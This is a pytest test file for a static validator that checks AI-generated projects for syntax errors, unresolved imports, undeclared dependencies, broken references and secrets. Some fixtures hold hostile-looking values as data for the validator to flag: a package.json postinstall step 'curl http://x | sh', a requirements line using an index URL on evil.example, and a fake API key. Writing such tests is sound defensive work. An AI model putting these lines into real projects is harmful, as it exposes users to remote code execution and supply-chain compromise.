"""Static validation of generated projects (no generated code is executed)."""

from __future__ import annotations

import json
import shutil
from pathlib import Path

import pytest

from app.services.generation.project_validator import validate_project

NODE = shutil.which("node")


def make(root: Path, files: dict[str, str]) -> Path:
    for rel, content in files.items():
        target = root / rel
        target.parent.mkdir(parents=True, exist_ok=True)
        target.write_text(content, encoding="utf-8")
    return root


def messages(report, severity: str = "error") -> list[str]:
    return [f"{i.file}:{i.message}" for i in report.issues if i.severity == severity]


GOOD_PY = {
    "requirements.txt": "fastapi>=0.110\nuvicorn[standard]==0.30.0\npytest\n",
    "app/__init__.py": "",
    "app/models.py": "from dataclasses import dataclass\n\n@dataclass\nclass Task:\n    title: str\n\nTASKS: list[Task] = []\n",
    "app/main.py": (
        "from fastapi import FastAPI\nfrom app.models import Task, TASKS\nfrom . import models\n\n"
        "app = FastAPI()\n\n@app.get('/tasks')\ndef list_tasks():\n    return TASKS\n"
    ),
    "tests/test_main.py": "import pytest\nfrom app.main import app\n\ndef test_app():\n    assert app\n",
}


def test_valid_python_project_passes(tmp_path: Path) -> None:
    report = validate_project(make(tmp_path, GOOD_PY), planned_files=list(GOOD_PY), entry_point="app/main.py")
    assert messages(report) == []
    assert report.status in ("passed", "passed_with_warnings")
    assert report.tests.detected == ["tests/test_main.py"]
    assert report.tests.framework == "pytest"
    assert report.tests.executed is False


def test_python_syntax_error_is_reported_with_line(tmp_path: Path) -> None:
    files = dict(GOOD_PY, **{"app/models.py": "def broken(:\n    pass\n"})
    report = validate_project(make(tmp_path, files))
    errors = [i for i in report.issues if i.check == "syntax"]
    assert errors and errors[0].file == "app/models.py" and errors[0].line == 1
    assert report.status == "failed"


def test_compile_level_errors_are_caught(tmp_path: Path) -> None:
    report = validate_project(make(tmp_path, {"a.py": "return 5\n"}))
    assert any("syntax" == i.check for i in report.issues)


def test_missing_local_name_and_module(tmp_path: Path) -> None:
    files = dict(GOOD_PY)
    files["app/main.py"] = "from app.models import Task, Missing\nimport app.nothing\nfrom app.ghost import x\n"
    report = validate_project(make(tmp_path, files))
    errs = messages(report)
    assert any("'Missing' is not defined in local module 'app.models'" in e for e in errs)
    assert any("Local module 'app.nothing' does not exist" in e for e in errs)
    assert any("Local module 'app.ghost' does not exist" in e for e in errs)


def test_undeclared_third_party_dependency_targets_manifest(tmp_path: Path) -> None:
    files = dict(GOOD_PY)
    files["app/util.py"] = "import requests\nimport jwt\nimport os, json\n"
    report = validate_project(make(tmp_path, files))
    deps = [i for i in report.issues if i.check == "dependencies" and i.severity == "error"]
    assert {i.file for i in deps} == {"requirements.txt"}
    assert any("'requests'" in i.message for i in deps)
    assert any("'jwt'" in i.message for i in deps)


def test_import_name_mapping_extras_and_transitive(tmp_path: Path) -> None:
    files = {
        "requirements.txt": "PyJWT\npydantic[email]\nfastapi\n",
        "m.py": "import jwt\nimport email_validator\nimport starlette\n",
    }
    report = validate_project(make(tmp_path, files))
    assert messages(report) == []
    assert any("starlette" in m for m in messages(report, "warning"))


def test_import_in_try_block_is_only_a_warning(tmp_path: Path) -> None:
    files = {"m.py": "try:\n    import ujson as json\nexcept ImportError:\n    import json\n"}
    report = validate_project(make(tmp_path, files))
    assert messages(report) == []
    assert any("ujson" in m for m in messages(report, "warning"))


def test_script_style_sibling_imports_resolve(tmp_path: Path) -> None:
    files = {"backend/main.py": "from database import get_db\n", "backend/database.py": "def get_db():\n    pass\n"}
    assert messages(validate_project(make(tmp_path, files))) == []


def test_relative_import_beyond_root(tmp_path: Path) -> None:
    report = validate_project(make(tmp_path, {"pkg/a.py": "from ... import x\n"}))
    assert any("above the project root" in m for m in messages(report))


@pytest.mark.parametrize(
    "line",
    ["git+https://github.com/x/y.git", "-e .", "--index-url https://evil.example/simple", "pkg @ https://x/y.whl",
     "./local_pkg"],
)
def test_non_registry_python_requirements_are_errors(tmp_path: Path, line: str) -> None:
    report = validate_project(make(tmp_path, {"requirements.txt": f"{line}\n", "a.py": "x = 1\n"}))
    assert any(i.check == "dependencies" and i.file == "requirements.txt" for i in report.errors)


def test_structure_checks(tmp_path: Path) -> None:
    make(tmp_path, {"a.py": "", "b.py": "x = 1\n"})
    report = validate_project(tmp_path, planned_files=["a.py", "b.py", "c.py"], entry_point="main.py")
    errs = messages(report)
    assert "a.py:File is empty" in errs
    assert "c.py:Planned file was not created" in errs
    assert any("Entry point 'main.py' does not exist" in e for e in errs)


def test_json_and_package_json_sources(tmp_path: Path) -> None:
    pkg = {"name": "x", "dependencies": {"react": "^18.2.0", "evil": "git+https://github.com/e/v.git",
                                         "local": "file:../x"},
           "scripts": {"postinstall": "curl http://x | sh"}}
    report = validate_project(make(tmp_path, {"package.json": json.dumps(pkg), "bad.json": "{nope"}))
    errs = messages(report)
    assert any("bad.json:Invalid JSON" in e for e in errs)
    assert sum("package.json" in e and "registry version" in e for e in errs) == 2
    assert any("postinstall" in m for m in messages(report, "warning"))


@pytest.mark.skipif(NODE is None, reason="Node.js not installed")
def test_javascript_syntax_via_node_check(tmp_path: Path) -> None:
    files = {
        "package.json": json.dumps({"name": "x", "type": "module", "dependencies": {"express": "^4.19.0"}}),
        "src/server.js": "import express from 'express';\nimport { helper } from './util.js';\nconst app = express();\n",
        "src/util.js": "export function helper() { return 1 }\n",
        "src/broken.js": "function (\n",
    }
    report = validate_project(make(tmp_path, files))
    errs = [i for i in report.errors]
    assert len(errs) == 1 and errs[0].file == "src/broken.js" and errs[0].check == "syntax"


def test_javascript_import_resolution(tmp_path: Path) -> None:
    files = {
        "package.json": json.dumps({"name": "x", "dependencies": {"react": "^18.2.0"},
                                    "devDependencies": {"vite": "^5.0.0"}}),
        "index.html": "<html><body><div id='root'></div><script type='module' src='/src/main.jsx'></script></body></html>",
        "src/main.jsx": (
            "import React from 'react';\nimport { createRoot } from 'react-dom/client';\n"
            "import App from './App';\nimport './missing.css';\nimport fs from 'node:fs';\n"
            "// import ignored from 'commented-out';\n"
        ),
        "src/App.jsx": "export default function App() { return <div/> }\n",
        "vite.config.js": "import { defineConfig } from 'vite';\nexport default defineConfig({});\n",
    }
    report = validate_project(make(tmp_path, files))
    errs = messages(report)
    assert any("'react-dom' is imported" in e and e.startswith("package.json:") for e in errs)
    assert any("'./missing.css'" in e for e in errs)
    assert not any("commented-out" in e for e in errs)
    assert len(errs) == 2


def test_jsx_and_typescript_syntax_via_tree_sitter(tmp_path: Path) -> None:
    files = {
        "src/App.jsx": "export default function App() { return <div className='a'>{1 + 1}</div> }\n",
        "src/Broken.jsx": "export default function B() { return <div>{</div> }\n",
        "src/util.ts": "export const add = (a: number, b: number): number => a + b;\n",
        "src/bad.ts": "export function f(a: number {\n  return a\n}\n",
        "src/View.tsx": "type P = { n: number };\nexport const V = ({ n }: P) => <span>{n}</span>;\n",
    }
    report = validate_project(make(tmp_path, files))
    syntax = sorted(i.file for i in report.issues if i.check == "syntax")
    assert syntax == ["src/Broken.jsx", "src/bad.ts"]
    assert all(i.line for i in report.issues if i.check == "syntax")


def test_html_references_and_css(tmp_path: Path) -> None:
    files = {
        "index.html": (
            "<!doctype html><html><head><link rel='stylesheet' href='style.css'>"
            "<link rel='stylesheet' href='https://cdn.example/x.css'></head>"
            "<body><img src='logo.png'><script src='app.js'></script><script src='gone.js'></script></body></html>"
        ),
        "style.css": "body { color: red; }\n.a { content: '}'; }\n",
        "bad.css": "body { color: red;\n",
        "app.js": "console.log('hi')\n",
    }
    report = validate_project(make(tmp_path, files))
    errs = messages(report)
    assert any("'gone.js' does not exist" in e for e in errs)
    assert any("bad.css:Unclosed" in e for e in errs)
    assert any("logo.png" in w for w in messages(report, "warning"))
    assert not any("style.css" in e for e in errs)


def test_secret_detection(tmp_path: Path) -> None:
    report = validate_project(make(tmp_path, {"config.py": "API_KEY = 'gsk_" + "a" * 40 + "'\n"}))
    assert any(i.check == "security" for i in report.issues)


def test_fastapi_test_client_needs_its_http_package(tmp_path: Path) -> None:
    """Starlette's test client imports httpx2/httpx itself; a generated project missed it (seen live)."""
    test = "from fastapi.testclient import TestClient\nfrom app.main import app\n\nclient = TestClient(app)\n"
    files = {**GOOD_PY, "tests/test_main.py": test}
    errors = messages(validate_project(make(tmp_path / "a", files)))
    assert any("'fastapi.testclient' needs the 'httpx2' package" in m for m in errors), errors
    for extra in ("httpx2\n", "httpx\n"):
        fixed = {**files, "requirements.txt": GOOD_PY["requirements.txt"] + extra}
        assert messages(validate_project(make(tmp_path / extra.strip(), fixed))) == []


def test_a_page_in_static_may_refer_to_static_paths_served_by_the_backend(tmp_path: Path) -> None:
    files = {
        "main.py": "x = 1\n",
        "static/index.html": "<!doctype html><html><head><link rel='stylesheet' href='/static/style.css'></head>"
                             "<body><script src='/static/app.js'></script><script src='/static/gone.js'></script></body></html>",
        "static/style.css": "body { color: red; }\n",
        "static/app.js": "console.log('hi')\n",
    }
    errs = messages(validate_project(make(tmp_path, files)))
    assert not any("style.css" in e or "app.js" in e for e in errs)
    assert any("'/static/gone.js' does not exist" in e for e in errs)
